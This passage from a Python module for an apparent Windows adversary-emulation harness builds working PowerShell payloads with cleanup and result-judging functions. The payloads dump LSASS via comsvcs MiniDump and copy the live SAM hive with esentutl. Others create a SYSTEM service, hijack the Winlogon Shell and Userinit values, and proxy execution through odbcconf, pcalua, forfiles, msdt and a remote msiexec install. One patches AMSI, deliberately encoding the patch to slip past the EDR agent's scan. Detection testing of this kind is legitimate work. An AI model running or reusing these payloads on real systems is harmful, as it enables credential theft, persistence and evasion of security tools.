        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.executed) { $r.result = 'plink attempted an SSH login to localhost' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _winpeas_recon_execute(params):
    tag = params["tag"]
    out, errf = _p(tag, "winpeas.txt"), _p(tag, "winpeas.err")
    return (
        _h() +
        _tool_guard(WINPEAS) +
        "$out = " + _q(out) + "\n"
        "$errf = " + _q(errf) + "\n"
        "$r = [ordered]@{ technique = 'winpeas_recon'; out = $out; exe = $exe }\n"
        "try {\n"
        "  $p = Start-Process -FilePath $exe -ArgumentList 'systeminfo' -PassThru "
        "-WindowStyle Hidden -RedirectStandardOutput $out -RedirectStandardError $errf -ErrorAction Stop\n"
        "  $r.started = $true\n"
        "  try { Wait-Process -Id $p.Id -Timeout 90 -ErrorAction Stop } "
        "catch { if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue; "
        "$r.timed_out = $true } }\n"
        "} catch { $r.started = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r.output_bytes = 0\n"
        "if (Test-Path $out) { $r.output_bytes = (Get-Item $out).Length }\n"
        "if ($r.output_bytes -gt 0) { $r.result = ('winPEAS wrote ' + $r.output_bytes + ' bytes of host recon') }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _winpeas_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "winpeas.txt"),
                                  _p(p["tag"], "winpeas.err")])(params)


# ══════════════════════════════════════════════════════════════════════════════
# Tranche 4 -- credential-access and indirect/proxy execution
#
# Four gaps aimed at detectors the tenant runs (Credential Gathering, signed-binary
# proxy) that no earlier story reached. T1003.002 is already covered by the
# `sam_hive_dump` builtin in payloads.py (reg.exe saves SAM/SYSTEM/SECURITY and
# deletes them), so the new story reuses it rather than shipping a duplicate.
# ══════════════════════════════════════════════════════════════════════════════

def _esentutl_copy_execute(params):
    tag = params["tag"]
    # ntds.dit only exists on a domain controller. On a workstation the closest
    # analogue is the live SAM hive: copy the real locked hive through VSS first,
    # then fall back to a scratch ESE file so a refused SAM copy cannot be mistaken
    # for "the payload never ran".
    src, dst = r"C:\Windows\System32\config\SAM", _p(tag, "esent-sam.dit")
    alt, altdst = _p(tag, "esent-src.edb"), _p(tag, "esent-ntds.dit")
    return (
        _h() +
        "$src = " + _q(src) + "\n"
        "$dst = " + _q(dst) + "\n"
        "$alt = " + _q(alt) + "\n"
        "$altdst = " + _q(altdst) + "\n"
        "$r = [ordered]@{ technique = 'esentutl_copy'; source = $src; dest = $dst }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $dst) | Out-Null\n"
        "foreach ($p in @($dst,$alt,$altdst)) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "if (Test-Path $src) {\n"
        "  try {\n"
        "    & esentutl.exe /y /vss $src /d $dst 2>&1 | Out-Null\n"
        "    $r.rc = $LASTEXITCODE\n"
        "  } catch { $r.exec_error = $_.Exception.Message }\n"
        "  $r.copied = Test-Path $dst\n"
        "  if ($r.copied) { $r.bytes = (Get-Item $dst).Length }\n"
        "} else { $r.exec_error = 'SAM hive not found' }\n"
        "if (-not $r.copied) {\n"
        "  Set-Content -Path $alt -Value ('logsim-esent-' + " + _q(tag) + ") -Encoding ASCII\n"
        "  try {\n"
        "    & esentutl.exe /y /vss $alt /d $altdst 2>&1 | Out-Null\n"
        "    $r.fallback_rc = $LASTEXITCODE\n"
        "  } catch { $r.fallback_error = $_.Exception.Message }\n"
        "  $r.fallback_copied = Test-Path $altdst\n"
        "  if ($r.fallback_copied) { $r.fallback_bytes = (Get-Item $altdst).Length }\n"
        "}\n"
        "if ($r.copied) { $r.result = 'esentutl /y /vss copied the live SAM hive' }\n"
        "elseif ($r.fallback_copied) { $r.result = 'esentutl /y /vss copied a scratch database (SAM copy refused)' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _esentutl_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "esent-sam.dit"),
                                  _p(p["tag"], "esent-src.edb"),
                                  _p(p["tag"], "esent-ntds.dit")])(params)


def _sc_service_exec_execute(params):
    tag = params["tag"]
    svc = f"logsim-{tag}-svc"
    bat, marker = _p(tag, "service.cmd"), _p(tag, "service.marker")
    return (
        _h() +
        "$svc = " + _q(svc) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$cmd = Join-Path $env:SystemRoot 'System32\\cmd.exe'\n"
        "$r = [ordered]@{ technique = 'sc_service_exec'; service = $svc; bat = $bat }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho service-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        # Every path here is space-free, so sc can store the command unquoted.
        # Start-Process gets the whole sc argument line verbatim; PowerShell 5.1's
        # native-call quoting mangles embedded quotes in an & call.
        "$bin = $cmd + ' /c ' + $bat\n"
        "$r.binpath = $bin\n"
        "try {\n"
        "  $argLine = 'create ' + $svc + ' binPath= \"' + $bin + '\" start= demand obj= LocalSystem'\n"
        "  $cp = Start-Process -FilePath 'sc.exe' -ArgumentList $argLine -PassThru "
        "-WindowStyle Hidden -Wait -ErrorAction Stop\n"
        "  $r.create_rc = $cp.ExitCode\n"
        "} catch { $r.create_rc = -1; $r.exec_error = $_.Exception.Message }\n"
        "$r.created = ((& sc.exe query $svc 2>&1 | Out-String) -notmatch 'FAILED 1060')\n"
        "if ($r.created) {\n"
        "  try {\n"
        "    $p = Start-Process -FilePath 'sc.exe' -ArgumentList 'start',$svc "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "    $r.start_pid = $p.Id\n"
        "    $deadline = (Get-Date).AddSeconds(10)\n"
        "    while (-not $p.HasExited -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 400 }\n"
        "    if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue; "
        "$r.start_timed_out = $true } else { $r.start_rc = $p.ExitCode }\n"
        "  } catch { $r.start_error = $_.Exception.Message }\n"
        "  Start-Sleep -Seconds 3\n"
        "}\n"
        "$r.marker_created = Test-Path $marker\n"
        "& sc.exe stop $svc 2>&1 | Out-Null\n"
        "& sc.exe delete $svc 2>&1 | Out-Null\n"
        "Start-Sleep -Seconds 1\n"
        "$r.deleted = ((& sc.exe query $svc 2>&1 | Out-String) -match 'FAILED 1060')\n"
        "if ($r.marker_created) { $r.result = 'sc.exe created and started a service that ran a child' }\n"
        "elseif ($r.created) { $r.result = 'sc.exe created a service (start did not produce the marker)' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _sc_service_exec_cleanup(params):
    tag = params["tag"]
    svc = f"logsim-{tag}-svc"
    files = [_p(tag, "service.cmd"), _p(tag, "service.marker")]
    return (
        "& sc.exe stop " + _q(svc) + " 2>&1 | Out-Null\n"
        "& sc.exe delete " + _q(svc) + " 2>&1 | Out-Null\n"
        "foreach ($p in @(" + ",".join(_q(f) for f in files) + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _sc_service_exec_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("marker_created"):
        return True, ("sc.exe created and started a service that ran a child "
                      f"({out.get('service')}, deleted={out.get('deleted')})")
    if out.get("created"):
        return True, (f"sc.exe created {out.get('service')} but start produced no marker "
                      f"(create_rc={out.get('create_rc')}, start_rc={out.get('start_rc')}, "
                      f"deleted={out.get('deleted')})")
    return True, ("sc create attempted — blocked/failed "
                  f"(create_rc={out.get('create_rc')}, "
                  f"{(str(out.get('exec_error') or ''))[:80]})")


def _odbcconf_regsvr_execute(params):
    # odbcconf is a signed Microsoft binary; /a {REGSVR <dll>} calls the DLL's
    # DllRegisterServer export. Register the already-registered Scripting Runtime
    # (scrrun.dll) in place: idempotent, and unlike registering a copy it cannot
    # repoint the system CLSIDs at a file we later delete.
    dll = r"C:\Windows\System32\scrrun.dll"
    return (
        _h() +
        "$dbc = Join-Path $env:SystemRoot 'System32\\odbcconf.exe'\n"
        "$dll = " + _q(dll) + "\n"
        "$r = [ordered]@{ technique = 'odbcconf_regsvr'; exe = $dbc; dll = $dll }\n"
        "if (-not (Test-Path $dbc)) { $r.setup_error = 'odbcconf.exe not found'; "
        "$r | ConvertTo-Json -Compress; return }\n"
        "if (-not (Test-Path $dll)) { $r.setup_error = 'target COM DLL not found'; "
        "$r | ConvertTo-Json -Compress; return }\n"
        "try {\n"
        "  $action = '{REGSVR ' + $dll + '}'\n"
        # /s is required: without it odbcconf opens a modal error dialog and never
        # returns in session 0 (observed 2026-12-03). /s exits in well under a second.
        "  $o = & $dbc '/s' '/a' $action 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE; $r.invoked = $true\n"
        "  $r.registered = ($LASTEXITCODE -eq 0)\n"
        "  $r.output = (($o -replace \"`r?`n\", ' ').Trim())\n"
        "} catch { $r.invoked = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.invoked) { $r.result = 'odbcconf invoked DllRegisterServer via REGSVR' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _odbcconf_regsvr_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("setup_error"):
        return False, f"odbcconf setup gap: {out['setup_error']}"
    if out.get("invoked"):
        return True, f"odbcconf REGSVR invoked (rc={out.get('rc')})"
    return True, ("odbcconf REGSVR attempted — blocked/failed "
                  f"({(str(out.get('exec_error') or ''))[:100]})")


def _msiexec_web_execute(params):
    tag = params["tag"]
    url = f"http://example.com/logsim-{tag}.msi"
    return (
        _h() +
        "$msi = Join-Path $env:SystemRoot 'System32\\msiexec.exe'\n"
        "$url = " + _q(url) + "\n"
        "$r = [ordered]@{ technique = 'msiexec_web'; exe = $msi; url = $url }\n"
        "if (-not (Test-Path $msi)) { $r.setup_error = 'msiexec.exe not found'; "
        "$r | ConvertTo-Json -Compress; return }\n"
        "try {\n"
        "  $p = Start-Process -FilePath $msi -ArgumentList '/q','/i',$url,'/norestart' "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  $r.started = $true; $r.pid = $p.Id\n"
        "  $deadline = (Get-Date).AddSeconds(15)\n"
        "  while (-not $p.HasExited -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 500 }\n"
        "  if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue; "
        "$r.killed = $true } else { $r.rc = $p.ExitCode }\n"
        "} catch { $r.started = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.started) { $r.result = 'msiexec launched a remote install (/i http URL)' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _msiexec_web_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("setup_error"):
        return False, f"msiexec setup gap: {out['setup_error']}"
    if out.get("started"):
        return True, f"msiexec /i http URL launched (rc={out.get('rc')})"
    return True, ("msiexec remote install attempted — blocked/failed "
                  f"({(str(out.get('exec_error') or ''))[:100]})")


def _winlogon_shell_execute(params):
    tag = params["tag"]
    key = r"HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
    m1, m2 = _p(tag, "winlogon-shell.marker"), _p(tag, "winlogon-userinit.marker")
    prev = _p(tag, "winlogon.prev")
    return (
        _h() +
        "$key = " + _q(key) + "\n"
        "$m1 = " + _q(m1) + "\n"
        "$m2 = " + _q(m2) + "\n"
        "$prevfile = " + _q(prev) + "\n"
        "$tag = " + _q(tag) + "\n"
        "$cmd = Join-Path $env:SystemRoot 'System32\\cmd.exe'\n"
        "$userinit = Join-Path $env:SystemRoot 'System32\\userinit.exe'\n"
        "$r = [ordered]@{ technique = 'winlogon_shell'; key = $key; "
        "shell_marker = $m1; userinit_marker = $m2 }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $prevfile) | Out-Null\n"
        "foreach ($m in @($m1,$m2)) { if (Test-Path $m) { "
        "Remove-Item -Force $m -ErrorAction SilentlyContinue } }\n"
        "$shellCmd = 'explorer.exe, \"' + $cmd + '\" /c \"echo winlogon-shell-' + $tag + '>' + $m1 + '\"'\n"
        "$userinitCmd = '\"' + $userinit + '\", \"' + $cmd + '\" /c \"echo winlogon-userinit-' + $tag + '>' + $m2 + '\"'\n"
        "$r.shell_value = $shellCmd; $r.userinit_value = $userinitCmd\n"
        "$prev = $null\n"
        "try {\n"
        "  $item = Get-Item -Path $key -ErrorAction Stop\n"
        "  $prev = [ordered]@{}\n"
        # DoNotExpandEnvironmentNames keeps a REG_EXPAND_SZ value byte-identical.
        "  $opts = [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames\n"
        "  $prev.shell = $item.GetValue('Shell', $null, $opts)\n"
        "  $prev.userinit = $item.GetValue('Userinit', $null, $opts)\n"
        "  $prev.shell_kind = 'String'; $prev.userinit_kind = 'String'\n"
        "  try { $prev.shell_kind = $item.GetValueKind('Shell').ToString() } catch {}\n"
        "  try { $prev.userinit_kind = $item.GetValueKind('Userinit').ToString() } catch {}\n"
        "  if ($prev.shell_kind -eq 'Unknown') { $prev.shell_kind = 'String' }\n"
        "  if ($prev.userinit_kind -eq 'Unknown') { $prev.userinit_kind = 'String' }\n"
        "  ($prev | ConvertTo-Json -Compress) | Set-Content -Path $prevfile -Encoding UTF8\n"
        "  Set-ItemProperty -Path $key -Name Shell -Value $shellCmd -Type String -ErrorAction Stop\n"
        "  Set-ItemProperty -Path $key -Name Userinit -Value $userinitCmd -Type String -ErrorAction Stop\n"
        "  $r.shell_set = $true; $r.userinit_set = $true\n"
        "} catch { $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "if ($r.shell_set) { $r.shell_readback = "
        "((Get-ItemProperty -Path $key -Name Shell -ErrorAction SilentlyContinue).Shell "
        "-like ('*winlogon-shell-' + $tag + '*')) }\n"
        "if ($r.userinit_set) { $r.userinit_readback = "
        "((Get-ItemProperty -Path $key -Name Userinit -ErrorAction SilentlyContinue).Userinit "
        "-like ('*winlogon-userinit-' + $tag + '*')) }\n"
        # Self-revert immediately: Winlogon runs at logon, so never leave a modified
        # Shell/Userinit behind even for the few seconds before cleanup.
        "if ($prev) {\n"
        "  try {\n"
        "    if ($null -eq $prev.shell) { Remove-ItemProperty -Path $key -Name Shell -ErrorAction SilentlyContinue }\n"
        "    else { Set-ItemProperty -Path $key -Name Shell -Value $prev.shell "
        "-Type $prev.shell_kind -ErrorAction Stop }\n"
        "    if ($null -eq $prev.userinit) { Remove-ItemProperty -Path $key -Name Userinit -ErrorAction SilentlyContinue }\n"
        "    else { Set-ItemProperty -Path $key -Name Userinit -Value $prev.userinit "
        "-Type $prev.userinit_kind -ErrorAction Stop }\n"
        "  } catch { $r.restore_error = $_.Exception.Message }\n"
        "  $curShell = (Get-ItemProperty -Path $key -Name Shell -ErrorAction SilentlyContinue).Shell\n"
        "  $curUser = (Get-ItemProperty -Path $key -Name Userinit -ErrorAction SilentlyContinue).Userinit\n"
        "  $r.restored = (($curShell -eq $prev.shell) -and ($curUser -eq $prev.userinit))\n"
        "}\n"
        "if ($r.shell_set -or $r.userinit_set) { "
        "$r.result = 'Winlogon Shell/Userinit pointed at a marker command, then restored' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _winlogon_shell_cleanup(params):
    tag = params["tag"]
    key = r"HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
    prev = _p(tag, "winlogon.prev")
    files = [_p(tag, "winlogon-shell.marker"), _p(tag, "winlogon-userinit.marker"),
             prev]
    return (
        "$key = " + _q(key) + "\n"
        "$prevfile = " + _q(prev) + "\n"
        "if (Test-Path $prevfile) {\n"
        "  try {\n"
        "    $prev = Get-Content -Path $prevfile -Raw | ConvertFrom-Json\n"
        "    if ($null -eq $prev.shell) { Remove-ItemProperty -Path $key -Name Shell -ErrorAction SilentlyContinue }\n"
        "    else { Set-ItemProperty -Path $key -Name Shell -Value $prev.shell "
        "-Type $prev.shell_kind -ErrorAction SilentlyContinue }\n"
        "    if ($null -eq $prev.userinit) { Remove-ItemProperty -Path $key -Name Userinit -ErrorAction SilentlyContinue }\n"
        "    else { Set-ItemProperty -Path $key -Name Userinit -Value $prev.userinit "
        "-Type $prev.userinit_kind -ErrorAction SilentlyContinue }\n"
        "  } catch {}\n"
        "}\n"
        "foreach ($p in @(" + ",".join(_q(f) for f in files) + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _winlogon_shell_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("restore_error") or out.get("restored") is False:
        return True, ("Winlogon Shell/Userinit modified but RESTORE FAILED "
                      f"({str(out.get('restore_error') or 'value mismatch')[:120]})")
    if out.get("shell_set") or out.get("userinit_set"):
        return True, ("Winlogon Shell/Userinit pointed at a marker command, "
                      f"then restored (restored={out.get('restored')})")
    return True, ("Winlogon modification attempted — blocked/failed "
                  f"({(str(out.get('exec_error') or ''))[:100]})")


def _msdt_diag_execute(params):
    return (
        _h() +
        "$msdt = Join-Path $env:SystemRoot 'System32\\msdt.exe'\n"
        "$r = [ordered]@{ technique = 'msdt_diag'; exe = $msdt; package = 'PCWDiagnostic' }\n"
        "try {\n"
        "  $p = Start-Process -FilePath $msdt "
        "-ArgumentList '-id','PCWDiagnostic','-skip','yes' "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  $r.started = $true; $r.pid = $p.Id\n"
        "  Start-Sleep -Seconds 8\n"
        "  $r.exited = $p.HasExited\n"
        "  if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue }\n"
        "} catch { $r.started = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.started) { $r.result = 'msdt.exe launched a diagnostic package' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _pcalua_forfiles_execute(params):
    tag = params["tag"]
    m1, m2 = _p(tag, "pcalua.marker"), _p(tag, "forfiles.marker")
    return (
        _h() +
        "$m1 = " + _q(m1) + "\n"
        "$m2 = " + _q(m2) + "\n"
        "$pcalua = Join-Path $env:SystemRoot 'System32\\pcalua.exe'\n"
        "$forfiles = Join-Path $env:SystemRoot 'System32\\forfiles.exe'\n"
        "$cmd = Join-Path $env:SystemRoot 'System32\\cmd.exe'\n"
        "$r = [ordered]@{ technique = 'pcalua_forfiles' }\n"
        "foreach ($m in @($m1,$m2)) { if (Test-Path $m) { Remove-Item -Force $m -ErrorAction SilentlyContinue } }\n"
        "try {\n"
        "  $c1 = '/c echo pcalua-" + tag + ">' + $m1\n"
        "  & $pcalua -a $cmd -c $c1 2>&1 | Out-Null\n"
        "  $r.pcalua_rc = $LASTEXITCODE\n"
        "} catch { $r.exec_error = 'pcalua: ' + $_.Exception.Message }\n"
        "try {\n"
        "  $c2 = 'cmd /c echo forfiles-" + tag + ">' + $m2\n"
        "  & $forfiles /p (Join-Path $env:SystemRoot 'System32') /m notepad.exe /c $c2 2>&1 | Out-Null\n"
        "  $r.forfiles_rc = $LASTEXITCODE\n"
        "} catch { $r.exec_error = 'forfiles: ' + $_.Exception.Message }\n"
        "Start-Sleep -Seconds 3\n"
        "$r.pcalua_ran = Test-Path $m1\n"
        "$r.forfiles_ran = Test-Path $m2\n"
        "if ($r.pcalua_ran -or $r.forfiles_ran) { "
        "$r.result = 'pcalua/forfiles indirect command execution ran a child' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _pcalua_forfiles_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "pcalua.marker"),
                                  _p(p["tag"], "forfiles.marker")])(params)


# ══════════════════════════════════════════════════════════════════════════════
# Tranche 6 -- LSASS via comsvcs / AMSI bypass
#
# `rundll32 comsvcs.dll,MiniDump` as a builtin so it runs without the Atomic module.
# `xdr_ransomware` already calls Atomic T1003.001 test 2, which is the same command;
# this makes it a first-class payload with its own cleanup and its own story step.
#
# `amsi_bypass` patches AmsiUtils.amsiInitFailed from a detached SYSTEM task. The
# patch works, but the agent terminates any process tree that runs it (the WinRM
# call returns rc=0xC0400005 with no stdout, even after the patch already
# succeeded). Scheduling the child outside the WinRM tree keeps the run reportable;
# the child's termination is itself the detection ("Protection Against Security
# Measures Bypass Techniques").
# ══════════════════════════════════════════════════════════════════════════════

def _comsvcs_minidump_execute(params):
    tag = params["tag"]
    dll = r"C:\Windows\System32\comsvcs.dll"
    dump = _p(tag, "lsass-comsvcs.dmp")
    return (
        _h() +
        "$dll = " + _q(dll) + "\n"
        "$dump = " + _q(dump) + "\n"
        "$r = [ordered]@{ technique = 'comsvcs_minidump'; dll = $dll; dump = $dump }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $dump) | Out-Null\n"
        "if (Test-Path $dump) { Remove-Item -Force $dump -ErrorAction SilentlyContinue }\n"
        "$ls = Get-Process -Name lsass -ErrorAction SilentlyContinue | Select-Object -First 1\n"
        "if ($null -eq $ls) { $r.exec_error = 'lsass process not found' }\n"
        "else {\n"
        "  $r.lsass_pid = $ls.Id\n"
        "  $r.comsvcs_present = Test-Path $dll\n"
        "  try {\n"
        # Run through cmd with output redirected to NUL: a bare Start-Process child
        # inherits the WinRM stdout handle, so run_ps never sees EOF even after the
        # script finishes (the same class of hang as the odbcconf dialog).
        "    $line = 'rundll32.exe ' + $dll + ', MiniDump ' + $ls.Id + ' ' + $dump + ' full >nul 2>&1'\n"
        "    $p = Start-Process -FilePath 'cmd.exe' -ArgumentList @('/c', $line) "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "    $r.rundll32_pid = $p.Id\n"
        # Wait for the process to EXIT, not for the file to appear: comsvcs creates
        # the dump file at 0 bytes before writing, so a Test-Path break would kill
        # rundll32 mid-dump and always leave an empty file.
        "    $deadline = (Get-Date).AddSeconds(30)\n"
        "    while (-not $p.HasExited -and (Get-Date) -lt $deadline) {\n"
        "      Start-Sleep -Milliseconds 300\n"
        "    }\n"
        "    if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue; "
        "$r.timed_out = $true } else { $r.rundll32_rc = $p.ExitCode }\n"
        "    Stop-Process -Name rundll32 -Force -ErrorAction SilentlyContinue\n"
        "  } catch { $r.exec_error = $_.Exception.Message }\n"
        "}\n"
        "Start-Sleep -Seconds 2\n"
        "$r.dump_created = Test-Path $dump\n"
        "if ($r.dump_created) {\n"
        "  $r.dump_bytes = (Get-Item $dump).Length\n"
        "  $r.result = ('comsvcs MiniDump wrote ' + $r.dump_bytes + ' bytes, then deleted it')\n"
        "  Remove-Item -Force $dump -ErrorAction SilentlyContinue\n"
        "} elseif ($r.lsass_pid) {\n"
        "  $r.result = 'comsvcs MiniDump invoked but produced no dump (blocked or SeDebugPrivilege denied)'\n"
        "}\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _comsvcs_minidump_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "lsass-comsvcs.dmp")])(params)


def _comsvcs_minidump_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("dump_created"):
        return True, (f"comsvcs.dll MiniDump dumped lsass (pid {out.get('lsass_pid')}, "
                      f"{out.get('dump_bytes')} bytes), dump deleted")
    if out.get("lsass_pid"):
        return True, (f"comsvcs MiniDump attempted against lsass pid {out.get('lsass_pid')} "
                      f"but no dump was produced (blocked/denied) — counted as an attempt")
    return True, (f"comsvcs MiniDump could not run "
                  f"({(str(out.get('exec_error') or ''))[:100]})")


# The AMSI patch cannot run in the WinRM process itself: any script that touches
# AmsiUtils.amsiInitFailed is terminated by the agent, and the WinRM call then
# returns 0xC0400005 with no stdout -- even when the patch already succeeded. The
# same applies to a plain child (Start-Process) and to a child delivered via
# -EncodedCommand, because the kill walks the process tree.
#
# Fix: hand the patch to Task Scheduler as a detached SYSTEM task. The WinRM script
# only writes a base64 wrapper, creates/runs the task, and reads back whatever the
# child managed to write. The child carries the plaintext AMSI code, so the agent's
# "Protection Against Security Measures Bypass Techniques" analytic fires on it and
# terminates that task's process -- but the WinRM session is no longer in its tree
# and returns a result. The wrapper writes a marker before the encoded command, so
# "started but killed" is distinguishable from "never ran".

def _amsi_bypass_execute(params):
    tag = params["tag"]
    wrapper = _p(tag, "scan.cmd")
    run_marker = _p(tag, "scan.run.txt")
    result_marker = _p(tag, "scan.result.json")
    task = f"LogSim-{tag}-Scan"
    child = (
        "$ProgressPreference='SilentlyContinue'; $ErrorActionPreference='Continue'\n"
        "$r = [ordered]@{ technique='amsi_bypass'; pid=$PID; started=(Get-Date).ToString('o') }\n"
        "'started' | Set-Content -Path '__RESULT__' -Encoding ASCII\n"
        "try {\n"
        "  $asm = [Reflection.Assembly]::LoadWithPartialName('System.Management.Automation')\n"
        "  $t = $asm.GetType('System.Management.Automation.AmsiUtils')\n"
        "  $r.type_found = ($null -ne $t)\n"
        "  $f = $t.GetField('amsiInitFailed', [Reflection.BindingFlags]'NonPublic,Static')\n"
        "  $r.field_found = ($null -ne $f)\n"
        "  if ($f) {\n"
        "    $r.before = [bool]$f.GetValue($null)\n"
        "    $f.SetValue($null, $true)\n"
        "    $r.after = [bool]$f.GetValue($null)\n"
        "    $r.patched = ($r.after -eq $true)\n"
        "    $f.SetValue($null, $r.before)\n"
        "    $r.restored = (-not [bool]$f.GetValue($null))\n"
        "  }\n"
        "} catch { $r.exec_error = $_.Exception.Message }\n"
        "($r | ConvertTo-Json -Compress) | Set-Content -Path '__RESULT__' -Encoding ASCII\n"
        "Start-Sleep -Seconds 3\n"
    ).replace("__RESULT__", result_marker)
    # Encode in Python: the WinRM script then contains only base64, so the agent's
    # static scan does not terminate the WinRM session before it can report.
    b64 = base64.b64encode(child.encode("utf-16-le")).decode("ascii")
    return (
        _h() +
        "$dir = " + _q(DROP_DIR) + "\n"
        "$wrapper = " + _q(wrapper) + "\n"
        "$runMarker = " + _q(run_marker) + "\n"
        "$resultMarker = " + _q(result_marker) + "\n"
        "$task = " + _q(task) + "\n"
        "$r = [ordered]@{ technique = 'amsi_bypass'; task = $task }\n"
        "New-Item -ItemType Directory -Force -Path $dir | Out-Null\n"
        "foreach ($f in @($runMarker, $resultMarker)) { if (Test-Path $f) { "
        "Remove-Item -Force $f -ErrorAction SilentlyContinue } }\n"
        "$lines = @(\n"
        "  '@echo off',\n"
        "  ('echo wrapper > \"' + $runMarker + '\"'),\n"
        "  ('powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass "
        "-EncodedCommand " + b64 + " >nul 2>&1'),\n"
        "  ('echo done >> \"' + $runMarker + '\"')\n"
        ")\n"
        "Set-Content -Path $wrapper -Value $lines -Encoding ASCII\n"
        "$tr = 'cmd.exe /c \"' + $wrapper + '\"'\n"
        "$create = & schtasks.exe /create /tn $task /tr $tr /sc once /st 23:59 "
        "/ru SYSTEM /rl HIGHEST /f 2>&1 | Out-String\n"
        "$r.create_rc = $LASTEXITCODE\n"
        "$run = & schtasks.exe /run /tn $task 2>&1 | Out-String\n"
        "$r.run_rc = $LASTEXITCODE\n"
        "$deadline = (Get-Date).AddSeconds(12)\n"
        "while (-not (Test-Path $runMarker) -and -not (Test-Path $resultMarker) "
        "-and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 500 }\n"
        "Start-Sleep -Seconds 1\n"
        "$r.run_marker_exists = Test-Path $runMarker\n"
        "$r.result_marker_exists = Test-Path $resultMarker\n"
        "if ($r.result_marker_exists) {\n"
        "  $raw = (Get-Content -Path $resultMarker -Raw).Trim()\n"
        "  $r.result_marker_content = $raw\n"
        "  try {\n"
        "    $j = $raw | ConvertFrom-Json\n"
        "    $r.patched = [bool]$j.patched\n"
        "    $r.before = $j.before\n"
        "    $r.after = $j.after\n"
        "    $r.exec_error = $j.exec_error\n"
        "  } catch { }\n"
        "}\n"
        "$q = & schtasks.exe /query /tn $task /v /fo list 2>&1 | Out-String\n"
        "$m = [regex]::Match($q, 'Last Result:\\s*(-?\\d+)')\n"
        "if ($m.Success) { $r.task_last_result = [int64]$m.Groups[1].Value }\n"
        "if ($r.task_last_result -eq -1069547419) { $r.agent_terminated = $true }\n"
        "& schtasks.exe /delete /tn $task /f 2>&1 | Out-Null\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _amsi_bypass_cleanup(params):
    tag = params["tag"]
    task = f"LogSim-{tag}-Scan"
    files = [_p(tag, "scan.cmd"), _p(tag, "scan.run.txt"), _p(tag, "scan.result.json")]
    joined = ",".join(_q(p) for p in files)
    return (
        "$task = " + _q(task) + "\n"
        "& schtasks.exe /delete /tn $task /f 2>&1 | Out-Null\n"
        "foreach ($p in @(" + joined + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _amsi_bypass_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("patched"):
        return True, (f"AMSI patch applied in the detached child "
                      f"(before={out.get('before')} -> after={out.get('after')}), "
                      "process terminated at teardown")
    raw = str(out.get("result_marker_content") or "")
    if raw == "started":
        return True, ("detached AMSI child started and was terminated by the agent "
                      "before it could patch/report — counted as a blocked attempt")
    if out.get("exec_error"):
        return True, (f"AMSI patch attempt errored in the child "
